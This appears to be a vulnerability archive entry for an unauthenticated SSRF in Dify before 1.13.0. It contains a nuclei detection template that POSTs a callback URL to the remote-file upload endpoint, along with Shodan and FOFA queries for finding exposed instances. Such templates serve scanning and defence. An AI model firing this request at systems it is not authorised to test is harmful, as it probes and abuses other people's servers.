---
title: 'dify-ssrf-remote-upload: Dify < 1.13.0 - Unauthenticated SSRF via Remote File Upload'
cve: ''
severity: 高危
type: ''
vendor: langgenius
product: Dify
published: '2026-06-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dify/dify-ssrf-remote-upload.yaml
biupoc_url: https://poc.biu.life/ti/BBJWkfRvpF6h-sPlhgSqebNbYCYzbjlN4o6iJ_nRbvjcqYjJml4Qe9JFQrLGvYZabkjwSBxVcqwrmHmLRfoC8O9eYht_KmJN8NROk3LtfDP1hVb3W4YZqWecYW5LbsAbWPl_iNk
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/27735139598
- https://pentest-tools.com/vulnerabilities-exploits
- https://projectdiscovery.io/nuclei
- https://github.com/langgenius/dify/issues/31972
- https://nvd.nist.gov/vuln/detail/CVE-2025-29720
- https://huntr.com/repos/langgenius/dify
- https://app.opencve.io/cve/?vendor=dify
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2025-29720
---

# dify-ssrf-remote-upload: Dify < 1.13.0 - Unauthenticated SSRF via Remote File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BBJWkfRvpF6h-sPlhgSqebNbYCYzbjlN4o6iJ_nRbvjcqYjJml4Qe9JFQrLGvYZabkjwSBxVcqwrmHmLRfoC8O9eYht_KmJN8NROk3LtfDP1hVb3W4YZqWecYW5LbsAbWPl_iNk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dify
- **收录日期**：2026-06-24
- **PoC 状态**：Public

## 描述

Detected Dify prior to 1.13.0 is vulnerable to unauthenticated Server-Side Request Forgery via the /console/api/remote-files/upload endpoint. The endpoint accepted a user-controlled URL parameter and issued HTTP requests from the server without authentication or SSRF protections such as private IP blocking.

## PoC

```yaml
id: dify-ssrf-remote-upload

info:
  name: Dify < 1.13.0 - Unauthenticated SSRF via Remote File Upload
  author: 0x_Akoko
  severity: high
  description: |
    Detected Dify prior to 1.13.0 is vulnerable to unauthenticated Server-Side Request Forgery via the /console/api/remote-files/upload endpoint. The endpoint accepted a user-controlled URL parameter and issued HTTP requests from the server without authentication or SSRF protections such as private IP blocking.
  reference:
    - https://github.com/langgenius/dify/security/advisories/GHSA-8235-vv5j-mmvg
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 2
    vendor: langgenius
    product: dify
    shodan-query: title:"Dify"
    fofa-query: title="Dify" || body="dify"
  tags: dify,ssrf,unauth,ai

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - 'contains_any(body, "<title>Dify</title>", "dify")'
        condition: and
        internal: true

  - raw:
      - |
        POST /console/api/remote-files/upload HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"url":"http://{{interactsh-url}}/ssrf-test"}

    matchers:
      - type: dsl
        dsl:
          - 'contains(interactsh_protocol, "http")'
        condition: and
# digest: 490a00463044021f4d57777a0fb8e20dfe12264bab4182a435148eb6bfed75f8e3d547718ea8cc022100fe9247cfd31fbd50430d4cb03edce00a4a9c73cc1c7c28dc014f5f01004849ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_dify-ssrf-remote-upload-dify-1-13-0-unauthenticated-ssrf-via-remote-file-upload.yaml`](../../pocs/2026/2026_dify-ssrf-remote-upload-dify-1-13-0-unauthenticated-ssrf-via-remote-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dify/dify-ssrf-remote-upload.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/27735139598
- https://pentest-tools.com/vulnerabilities-exploits
- https://projectdiscovery.io/nuclei
- https://github.com/langgenius/dify/issues/31972
- https://nvd.nist.gov/vuln/detail/CVE-2025-29720
- https://huntr.com/repos/langgenius/dify
- https://app.opencve.io/cve/?vendor=dify
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2025-29720
